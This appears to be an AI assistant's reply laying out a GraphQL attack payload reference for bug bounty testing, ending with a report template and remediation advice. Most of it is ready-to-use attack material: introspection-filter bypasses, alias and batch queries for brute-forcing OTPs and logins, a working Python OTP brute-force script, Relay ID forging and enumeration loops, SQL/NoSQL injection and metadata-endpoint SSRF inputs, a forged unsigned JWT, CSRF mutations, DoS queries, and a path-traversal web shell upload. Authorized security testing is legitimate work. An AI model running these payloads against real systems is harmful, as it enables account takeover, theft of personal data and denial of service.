Here is the **GraphQL Security Issues payload, test-case, and bug-bounty reference** in English, using the same grouped plain-text format as the previous lists. Replace `TARGET`, `evil.example`, `COLLABORATOR_DOMAIN`, and `<code>` with your own values.

**Core rule before testing:** GraphQL exposes the **entire schema behind one endpoint**, so the attack surface lives in **query structure**, not in URL paths. A finding is not complete when introspection returns the schema or when an alias overload returns 200. You must demonstrate **schema exposure of non-public elements**, **an authorization gap at a nested resolver**, **a rate-limit bypass that enables OTP/credential brute force**, or **a DoS condition on an authorized lab target**. `graphql-cop` is the fastest one-pass audit — it reports introspection status, field-suggestion leaks, GET-based CSRF risk, and unrestricted batching in a single run.


## 1. Endpoint Discovery and Fingerprinting — Baseline

A valid GraphQL endpoint answers the universal `__typename` probe. Probe common paths with `POST application/json`, and also try `GET` and `x-www-form-urlencoded` because some deployments accept all three.

**Universal endpoint probe:**

```json
{"query":"{__typename}"}
```

A response containing `{"data":{"__typename":"Query"}}` confirms the endpoint.

**Common paths to brute force:**

```text
/graphql
/graphiql
/graphql/console
/api/graphql
/api
/v1/graphql
/v2/graphql
/query
/api/query
/graphql.php
/graphql/api
/graphql/graphql
/playground
/explorer
/altair
```

Source: TORCH endpoint discovery list and common path set; PentesterFlow standard endpoint list.

**GET-based acceptance probe (CSRF risk signal):**

```text
GET /graphql?query={__typename}
GET /graphql?query={__schema{types{name}}}
```

Some servers enforce auth only on `POST`; the same query via `GET` may bypass that check.

**Fingerprinting tooling:**

```bash
python3 graphw00f.py -t https://TARGET/graphql
python3 graphql-cop.py -t https://TARGET/graphql
```

`graphw00f` identifies the engine (Apollo, Hasura, graphql-yoga, AWS AppSync) so payloads match default behaviors; `graphql-cop` gives the quick audit.

**Malformed-query error signal:**

```bash
curl -s -X POST https://TARGET/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{a]b"}'
```

A response mentioning `graphql` / `parse` / `error` confirms the endpoint even when `__typename` is filtered.


## 2. Introspection — Full Schema Dump and Filter Bypass

When introspection is enabled, a full query returns every type, field, argument, mutation, and subscription. When it is blocked, four bypass classes apply.

### 2a. Quick type listing and targeted dumps

```json
{"query":"{__schema{types{name fields{name}}}}"}
```

```json
{"query":"{__schema{mutationType{fields{name args{name type{name}}}}}}"}
```

```json
{"query":"{__schema{subscriptionType{fields{name args{name type{name}}}}}}"}
```

**Targeted `__type` query (when `__schema` is filtered but `__type` is not):**

```json
{"query":"{__type(name:\"User\"){name fields{name type{name kind}}}}"}
```

Apollo Server's `introspection: false` blocks both; a partial custom filter often permits `__type`.

### 2b. Introspection bypass — newline and whitespace after `__schema`

Regex filters that match `__schema{` miss a newline, space, or comma between the keyword and the brace, while GraphQL ignores that whitespace and the query remains valid.

```text
query { __schema
{ queryType { name } } }
```

```text
query { __schema  { queryType { name } } }
```

```text
query { __schema, { queryType { name } } }
```

**URL-encoded GET variant:**

```text
/api?query=query+IntrospectionQuery%7B+__schema%0a%7BqueryType%7Bname%7D%7D%7D
```

Source: TORCH introspection bypass — newline after `__schema` defeats the `__schema{` regex while the query remains valid.

### 2c. Aliased introspection bypass

Some WAFs or middleware block the literal `__schema` keyword. Alias it:

```json
{"query":"query { my_alias: __schema { types { name } } }"}
```

Source: PentesterFlow aliased introspection bypass.

### 2d. Alternative methods and content types

```text
GET /graphql?query={__schema{types{name}}}
POST /graphql   Content-Type: application/x-www-form-urlencoded
query=query{__schema{types{name}}}
```

Restrictions applied only to `POST application/json` are bypassed by `GET` or form-encoded bodies.

**Confirmation gate:** a schema dump is only a finding when it exposes **non-public elements** — hidden mutations, admin-only types, or sensitive fields not reachable from the UI. A dump that matches documented public queries is Informational.


## 3. Field Suggestions — Schema Leakage When Introspection Is Off

When introspection is disabled, most engines still emit “Did you mean …?” on a near-miss field. This leaks valid field and type names one suggestion at a time.

**Basic suggestion probe:**

```json
{"query":"{ user { secrt } }"}
```

Typical error:

```text
Cannot query field "secrt" on type "User". Did you mean "secret"?
```

**Type-level suggestion probe:**

```json
{"query":"{usr{id}}"}
```

```text
Cannot query field "usr" on type "Query". Did you mean "user"?
```

**Starter wordlist to iterate:**

```text
user
users
admin
admins
secret
secrets
config
internal
debug
token
passwordHash
ssn
internalNotes
updateRole
impersonate
```

**Automated reconstruction:**

```bash
python3 clairvoyance.py -t https://TARGET/graphql -w wordlist.txt -o schema.json
```

Clairvoyance iterates a wordlist, collects `Did you mean` hints, and assembles a reconstructed schema.

**Pitfalls:** `graphql-armor` `block-field-suggestion` or Apollo `NoSchemaIntrospectionCustomRule` with suggestion suppression returns no hints — not exploitable. A WAF may strip the “Did you mean” text; confirm the hint text is actually present before investing.


## 4. Alias Overloading — Rate-Limit Bypass and DoS

Aliases let you rename fields and send **multiple instances of the same field in one request**, bypassing GraphQL’s restriction on duplicate field names. A limiter that counts **HTTP requests** sees one request while the backend runs N resolvers.

### 4a. OTP brute force via aliases

```graphql
mutation {
  a: verifyOtp(phone:"+1234567890", code:"0001") { token }
  b: verifyOtp(phone:"+1234567890", code:"0002") { token }
  c: verifyOtp(phone:"+1234567890", code:"0003") { token }
  # ... up to N aliases
}
```

### 4b. Credential brute force via aliases

```graphql
mutation {
  login1: login(pass: 1111, username: "bob") { token }
  login2: login(pass: 2222, username: "bob") { token }
  login3: login(pass: 3333, username: "bob") { token }
}
```

Rate-limit protections that count per HTTP request are bypassed because all attempts arrive in a single request.

### 4c. Alias amplification for DoS (authorized lab targets only)

```graphql
query {
  a1: expensiveField
  a2: expensiveField
  a3: expensiveField
  # ... 100 or 1000 aliases
}
```

`graphql-cop`'s `alias_overloading` test sends **one query with 101 aliases**; the documented DoS proof uses **1000 aliases** of the same expensive field, forcing the backend to compute it 1000 times and potentially exhausting CPU or memory.

**JavaScript snippet to generate alias payloads from a password list:**

```javascript
copy(`123456,password,12345678,qwerty,...`.split(',').map((element,index)=>
  `bruteforce${index}:login(input:{password: "${element}", username: "carlos"}) { token }`
).join('\n'))
```

Source: TORCH alias-batching generator.

**Confirmation gate:** alias overload returning 200 is not a finding by itself. The finding is a **valid OTP/password returned among the aliased responses** (brute-force bypass), or a **measured resource exhaustion** on an authorized target (DoS).


## 5. Array Query Batching — Same Bypass, JSON Array Body

Some servers accept a **JSON array** as the request body and process each query independently. Use it to bypass per-request rate limits and brute-force 2FA codes or password reset tokens in a single HTTP request.

**Batch body:**

```json
[
  {"query":"mutation{login(user:\"x\",pin:\"0001\"){token}}"},
  {"query":"mutation{login(user:\"x\",pin:\"0002\"){token}}"},
  {"query":"mutation{login(user:\"x\",pin:\"0003\"){token}}"}
]
```

**graphql-cop batch probe:** an array of **10 identical queries** in one request.

**OTP brute-force loop (documented bounty pattern):**

```python
import requests
PHONE, BATCH = "+1234567890", 100
def batch(codes):
    return [{"query": 'mutation{verifyOtp(phone:"%s",code:"%s"){token}}'
             % (PHONE, c)} for c in codes]
for i in range(0, 10000, BATCH):
    codes = [str(z).zfill(4) for z in range(i, i+BATCH)]
    for idx, res in enumerate(requests.post(
        "https://TARGET/graphql", json=batch(codes)).json()):
        if res.get("data", {}).get("verifyOtp", {}).get("token"):
            print(f"[+] OTP: {codes[idx]}")
```

Source: HackerOne #976127 — batching bypassed OTP lock → full account takeover, **$20,000**.


## 6. Depth Attacks and Cyclic Recursion — DoS

If the server has no `depthLimit`, recursive types expand exponentially. Confirm DoS **only against authorized lab targets**.

**Progressive depth probe:**

```graphql
{ user { friends { friends { friends { friends { id } } } } } }
```

**Circular type chain (alternating A → B → A):**

```graphql
{
  a {
    fieldA {
      b {
        fieldB {
          a {
            fieldA {
              b { fieldB { id } }
            }
          }
        }
      }
    }
  }
}
```

**graphql-cop circular query introspection test:** one deeply nested introspection query (~5 levels).

**Depth limit bypass via subscriptions (CVE-2026-30241, Mercurius):** the `queryDepth` limit is applied to HTTP queries and mutations but **not to subscription queries over WebSocket**. Submit an arbitrarily deep subscription query to bypass the intended depth restriction on schemas with recursive types.


## 7. Authorization Gaps — Field-Level BOLA/IDOR

Authorization checks often live on outer fields only; inner resolvers fetch without scoping to the caller. Test every query and mutation with **no token, low-privilege token, and cross-user token**.

### 7a. Same field through different roots

```graphql
query { me { email } }
query { user(id: "<other-id>") { email } }
```

### 7b. Nested traversal

```graphql
query { order(id: X) { user { email phone ssn } } }
```

If the nested `user.email` or `user.phone` leaks data you cannot access directly, the inner resolver is missing an auth check.

### 7c. IDOR through Relay `node` IDs

Relay exposes a global `node` interface resolving any object by an opaque base64-encoded ID (`Type:numericID`).

**Decode and forge:**

```bash
echo -n "VXNlcjoxMjM=" | base64 -d    # → User:123
echo -n "User:124" | base64           # → forge another user's ID
```

```graphql
query { node(id: "VXNlcjoxMjQ=") { ... on User { id email role ssn } } }
```

**Sequential enumeration:**

```bash
for i in $(seq 1 100); do
  id=$(echo -n "User:$i" | base64)
  curl -s -X POST https://TARGET/graphql \
    -H "Content-Type: application/json" \
    -d "{\"query\":\"{ node(id: \\\"$id\\\") { ... on User { email phone } } }\"}"
done
```

Source: TORCH IDOR via `node()` and `getBlogPost(id)` probing.

### 7d. IDOR via hidden fields

Observe what IDs are returned normally; identify gaps and probe them directly. Use InQL Scanner to discover hidden fields such as `postPassword` that are not shown in the default UI response, then request them explicitly.

**Confirmation gate:** a 200 with an empty object is not a finding. Show **another user's actual PII or a field the UI never returns**.


## 8. GraphQL CSRF — GET, Form-Encoded, and Multipart

Apollo Server has built-in CSRF prevention: it refuses GraphQL requests that could have been sent by a spec-compliant browser without a preflight. The bypass surfaces are **GET queries**, **`x-www-form-urlencoded` POST**, and **multipart upload mutations** — all “simple requests” that skip preflight.

### 8a. GET-based CSRF

```text
GET /graphql?query=mutation{deleteUser(id:1)}
```

An HTML form on an external domain triggers authenticated mutations via GET with the query encoded in the URL, without custom headers.

### 8b. `x-www-form-urlencoded` POST CSRF

```http
POST /graphql
Content-Type: application/x-www-form-urlencoded

query=mutation{deleteUser(id:1)}
```

If the endpoint accepts form encoding or does not check Origin/CSRF token, mutations are CSRF-able.

### 8c. Multipart CSRF

`multipart/form-data` is a simple request; a browser can send an upload mutation cross-origin without preflight.

```http
POST /graphql
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="map"

{"0":["variables.f"]}
------x
Content-Disposition: form-data; name="0"; filename="poc.bin"

------
```

### 8d. Apollo XS-Search bypass (browser bug)

Apollo Server patched a browser bug that allowed bypass of XS-Search prevention via read-only cross-site request forgery. The fix: **GET requests with a `Content-Type` naming a type other than `application/json` are rejected**; GET requests with no Content-Type are still allowed.

**Test:** send `GET /graphql?query={...}` with no Content-Type, or with a non-JSON Content-Type, and observe whether the read-only query returns data cross-origin.

Source: CVE-2026-5423-related Apollo advisories and GHSA-hff2-gcpx-8f4p.


## 9. Subscription Security — WebSocket and SSE

Subscriptions run over persistent WebSocket connections and frequently bypass the auth and depth checks applied to HTTP.

### 9a. Forged JWT claims in `connectionParams` (CVE-2026-5423)

Any unauthenticated client that can open a GraphQL-over-WebSocket connection can forge arbitrary JWT claims (`sub`, `roles`) in `connectionParams.jwt` and have them accepted as authenticated identity for `@authentication` and `@subscriptionsAuthorization` directive evaluation.

```json
{
  "connectionParams": {
    "jwt": "eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiIsInJvbGVzIjpbImFkbWluIl19."
  }
}
```

### 9b. Depth limit bypass on subscriptions (CVE-2026-30241)

Deeply nested subscription queries over WebSocket bypass the `queryDepth` limit enforced on HTTP.

### 9c. Expired/missing token subscription

Connect the WebSocket with an expired or missing bearer token; some gateways tear down at token expiry, others do not. Hive-native HTTP subscriptions (SSE, multipart) may bypass the WebSocket gateway entirely — no mandatory bearer, no teardown at token expiry, no attempt limiter.

**Confirmation gate:** receiving a subscription event **restricted to an authenticated role** while unauthenticated is the finding.


## 10. Injection Through Resolver Arguments and Variables

Resolvers often pass arguments straight into a database query or server-side fetch. Test SQLi, NoSQLi, and SSRF through both inline arguments and **variables** — variable coercion paths can differ from document validation.

### 10a. SQL injection via variable

```json
{"query":"query($id:String!){ user(id:$id){ name } }",
 "variables":{"id":"1' OR '1'='1"}}
```

### 10b. NoSQL operator injection via variable

```json
{"query":"query($id:String!){ user(id:$id){ name } }",
 "variables":{"id":"{\"$ne\": null}"}}
```

### 10c. SSRF through URL-accepting fields

```graphql
query { image(url: "http://169.254.169.254/latest/meta-data/") { id } }
```

Look for fields such as `image(url: ...)`, `webhook(url: ...)`, or any resolver that fetches a URL server-side.

### 10d. Apollo Router `@inaccessible` variable bypass (CVE-2026-102284)

Apollo Router validates variable values against the **internal supergraph schema**, not the client-facing API schema with `@inaccessible` elements removed. A client can set an `@inaccessible` input-object field or enum value **through a variable** and have it forwarded to the subgraph, even though the same reference in the operation document is rejected.

**Exploit shape:** take a permitted mutation that accepts an input object, pass a variable whose value includes an `@inaccessible` field (for example an internal status or privileged code path), and observe whether the subgraph accepts it.

**Affected:** Apollo Router < 2.10.5 and 2.11.0–< 2.16.1; CVSS 5.3 Medium.

**Confirmation gate:** a resolver returning an error on the variable is not proof. Show **a state change or data access that the client-facing schema forbids**.


## 11. Directive Injection and Directive Flooding DoS

### 11a. `@skip` / `@include` abuse

`@skip(if: true)` removes a field from the response; `@include(if: true)` keeps it. A client can use these to **drop a field that an authorization wrapper depends on** or to manipulate response shape in ways the server does not expect.

```graphql
query ($pasteOnly: Boolean!) {
  owner @skip(if: $pasteOnly) { id email }
}
```

### 11b. Conflicting `@include` / `@skip`

`@skip(if: true)` skips the field even when `@include(if: true)` is also present; some engines evaluate every directive even when the field is skipped.

### 11c. Directive flooding DoS (CVE-2024-47614, async-graphql)

Repeated `@include`/`@skip` directives are re-evaluated per occurrence; a query with thousands of directives can exhaust the engine.

**Confirmation gate:** directive manipulation is a finding only when it produces a **response difference that leaks data or bypasses an auth wrapper**, or a measured DoS on an authorized target.


## 12. Multipart File Upload Abuse

When the schema exposes an `Upload` scalar and mutations such as `uploadAvatar`, `createMediaItem`, or `import*`, test beyond basic file validation.

**Path traversal in filename:**

```http
POST /graphql
Content-Type: multipart/form-data

0=@shell.php;filename=../../../var/www/html/shell.php
```

```text
0=@shell.php;filename=shell.php%00.jpg
```

Source: aw-junaid GraphQL multipart request examples.

**Multipart CSRF:** `multipart/form-data` is a simple request, so a browser can send an upload mutation cross-origin without preflight.

**Stream-consumption risk:** if validation fails or an auth check terminates execution early, uploaded file streams may never be consumed — a resource-exhaustion angle documented by graphql.org.


## 13. Real Bug Bounty and CVE-Derived Payloads

**HackerOne #976127 — batching bypassed OTP lock → full account takeover, $20,000.** Array batching of `verifyOtp` mutations in one HTTP request; the rate limiter counted requests, not operations.

**HackerOne #895601 — `user(id:)` query returned PII without auth, $15,000.** Introspection → IDOR chain: enumerate user IDs and read email/phone with no authorization check.

**HackerOne #745132 — Shopify introspection leaked private apps, $8,000.** Introspection left on in production exposed non-public schema elements.

**CVE-2026-102284 — Apollo Router `@inaccessible` variable bypass, CVSS 5.3.** `@inaccessible` input fields and enum values accepted through variables and forwarded to the subgraph.

**CVE-2026-5423 — graphql-go WebSocket subscription JWT forgery.** Unauthenticated client forges `sub`/`roles` in `connectionParams.jwt` and receives role-restricted subscription events.

**CVE-2026-30241 — Mercurius subscription depth limit bypass.** Deeply nested subscription queries over WebSocket bypass `queryDepth`; exponential data resolution on recursive schemas.

**CVE-2024-47614 — async-graphql directive flooding DoS.** Repeated `@include`/`@skip` re-evaluated per occurrence.

**GHSA-hff2-gcpx-8f4p — Apollo Router browser bug bypasses XS-Search prevention.** Read-only cross-site request forgery via GET with non-JSON Content-Type.


## 14. Burp Intruder and Tool Configuration

GraphQL fuzzing is **not a simple string replacement**. Most attacks require **valid query documents with varying arguments, aliases, or batch arrays**. Use the **GraphQL** tab in Burp Repeater or dedicated tools; load the payload lists below into Intruder as **variable values** or **alias counts**.

### 14a. `graphql-cop` — one-pass audit

```bash
python3 graphql-cop.py -t https://TARGET/graphql
```

Tests: introspection status, field suggestion leaks, GET-based query acceptance, alias overloading (101 aliases), batch query (10 identical queries), circular query introspection.

### 14b. Intruder payload list — variable values and query fragments

**Endpoint discovery paths (load as path position):**

```text
/graphql
/graphiql
/graphql/console
/api/graphql
/api
/v1/graphql
/v2/graphql
/query
/api/query
/graphql.php
/playground
/explorer
/altair
```

**Introspection bypass fragments (load as the `query` value, raw JSON-escaped):**

```json
{"query":"{__schema{types{name}}}"}
{"query":"query{__schema\n{queryType{name}}}"}
{"query":"query{__schema {queryType{name}}}"}
{"query":"query{__schema, {queryType{name}}}"}
{"query":"query{my_alias:__schema{types{name}}}"}
{"query":"{__type(name:\"User\"){name fields{name}}}"}
```

**Field-suggestion probes (load as `query` value):**

```json
{"query":"{usr{id}}"}
{"query":"{user{secrt}}"}
{"query":"{admin{__typename}}"}
{"query":"{secret{__typename}}"}
{"query":"{config{__typename}}"}
{"query":"{internal{__typename}}"}
{"query":"{debug{__typename}}"}
{"query":"{token{__typename}}"}
```

**IDOR variable payloads (load as `variables.id`):**

```text
1
2
3
admin
1' OR '1'='1
{"$ne": null}
{"$gt": ""}
```

**Alias count payloads (load as the number of aliases in a generated query):**

```text
10
50
100
101
500
1000
```

### 14c. Supporting tools

```text
InQL (Burp)          — schema parsing and per-field query generation
Clairvoyance         — field-suggestion schema reconstruction
graphw00f            — engine fingerprinting
graphql-cop          — one-pass configuration audit
BatchQL / CrackQL    — batching and query generation
GraphQL Voyager      — visual schema exploration
```

Source: TORCH and offensive-graphql tool lists.

### 14d. Intruder strategy

First send `{"query":"{__typename}"}` to every candidate path. If confirmed, send the full introspection query. If blocked, switch to the newline-after-`__schema` bypass and then the aliased `__schema` bypass. If all introspection paths fail, switch to field-suggestion probes and iterate the wordlist. For authorization, take the schema and test every query/mutation with no token and a cross-user token. For rate-limit bypass, test **alias batching before array batching** — aliases work on servers that reject JSON arrays. **Do not cycle through all payloads blindly** — each failed block tells you which defense is present, and the next payload class should match that defense.


## 15. Final Report Template

**Title**
GraphQL `[introspection exposure / field-level authorization bypass / alias batching / depth DoS / CSRF / subscription auth bypass]` in `[endpoint]` leading to `[schema disclosure / PII leak / account takeover / DoS]`

**Severity**
`[Critical / High / Medium]` — OTP brute-force bypass or full ATO via batching is Critical; PII leak via IDOR is High; schema disclosure of non-public elements is Medium–High; field suggestion leak with no sensitive elements is Low.

**Summary**
The GraphQL endpoint at `[endpoint]` `[leaves introspection enabled / does not enforce field-level authorization / does not cap aliases or batch operations / does not apply depth limits to subscriptions / accepts mutations via GET or form-encoded POST]`. An attacker can `[dump the full schema / read other users' data / brute-force OTPs in one request / trigger resource exhaustion / perform CSRF mutations]`.

**Affected Asset**
- Endpoint: `https://[target]/[graphql-path]`
- Attack class: `[introspection / field suggestion / alias overloading / array batching / depth attack / IDOR / CSRF / subscription auth / directive injection / multipart upload]`
- Confirmation channel: `[schema dump with non-public elements / another user's PII / valid OTP among aliased responses / measured DoS / cross-origin mutation / restricted subscription event]`

**Steps to Reproduce**
1. Confirm the endpoint with `{"query":"{__typename}"}`.
2. Send the full introspection query; if blocked, apply the newline-after-`__schema` bypass.
3. If introspection is fully disabled, send field-suggestion probes and reconstruct the schema with Clairvoyance.
4. Take the schema and test every query/mutation with no token and a cross-user token.
5. For batching, send an array of `verifyOtp` mutations or an alias-packed `login` mutation and confirm a valid token among the responses.
6. For depth DoS, send a deeply nested cyclic query and observe response time or error on an authorized target.
7. For CSRF, send a `GET` or `x-www-form-urlencoded` mutation and confirm state change cross-origin.
8. For subscriptions, connect over WebSocket with a forged `connectionParams.jwt` and confirm restricted events.

**Impact**
- Full schema disclosure of hidden mutations, admin-only types, and sensitive fields.
- Cross-user PII read via field-level authorization gaps and `node()` IDOR.
- OTP / password brute force at line speed via alias or array batching → account takeover.
- Denial of service via alias amplification, recursive depth, or directive flooding.
- CSRF-driven state changes via GET, form-encoded POST, or multipart uploads.
- Subscription event theft via forged WebSocket claims or depth-limit bypass.
- SSRF or injection through resolver arguments and variables.

**Remediation**
- Disable introspection in production; if it must stay, restrict it to authenticated admin roles.
- Suppress field suggestions in production (`graphql-armor block-field-suggestion`, Apollo `NoSchemaIntrospectionCustomRule`).
- Enforce field-level and object-level authorization in **every** resolver, not only on outer fields.
- Cap aliases per query, cap operations per batch, and rate-limit on **query cost**, not request count.
- Apply depth limits to HTTP queries, mutations, **and subscriptions**.
- Reject mutations via GET; require `application/json` and a CSRF token or Origin check for state-changing operations.
- Validate subscription `connectionParams` cryptographically; do not trust forged JWT claims.
- Sanitize multipart filenames; never pass them to a filesystem path.
- Validate variable values against the **client-facing** schema, not the internal supergraph schema.
- Use persisted queries (allowlisted hashes) for first-party clients to eliminate arbitrary query submission entirely.

**References**
- PortSwigger Web Security Academy: GraphQL API vulnerabilities learning path (introspection bypass, alias rate-limit bypass, GraphQL CSRF).
- OWASP WSTG-APIT-01; OWASP API4:2023.
- HackTricks: GraphQL.
- PayloadsAllTheThings: GraphQL Injection.
- HackerOne: #976127, #895601, #745132.
- CVE-2026-102284 (Apollo Router), CVE-2026-5423 (graphql-go WebSocket), CVE-2026-30241 (Mercurius), CVE-2024-47614 (async-graphql).
- GHSA-hff2-gcpx-8f4p (Apollo XS-Search bypass).


**Sources used for this reference**
kali-claw GraphQL Security Testing Guide (endpoint discovery, full introspection, sensitive type filtering); PentesterFlow GraphQL playbook (aliased introspection bypass, field suggestions, batching, alias overload, depth attacks, resolver injection, CSRF); TORCH GraphQL attacks wiki (introspection bypass newline, IDOR via arguments, alias and array batching, rate-limit bypass); PortSwigger GraphQL learning path (introspection defenses, alias rate-limit bypass, CSRF); offensive-graphql skill (endpoint fingerprinting, GraphQL Voyager/InQL, subscription and multipart surface); NeuroSploit field-suggestion specialist (Did-you-mean oracle, Clairvoyance, confirmation proof); hunt-graphql bounty skill (introspection → IDOR chain, batching → OTP bypass, field-suggestion exfil, HackerOne #976127 / #895601 / #745132); Apollo Router CVE-2026-102284 (variable coercion against supergraph schema, `@inaccessible` input bypass); graphql-go CVE-2026-5423 (WebSocket `connectionParams.jwt` forgery); Mercurius CVE-2026-30241 (subscription depth limit bypass); async-graphql CVE-2024-47614 (directive flooding DoS); Apollo XS-Search bypass GHSA-hff2-gcpx-8f4p (GET Content-Type enforcement); graphql-cop alias overloading and batch query probe sizes; HackTricks multipart upload and CSRF surface; aw-junaid multipart filename traversal payloads.
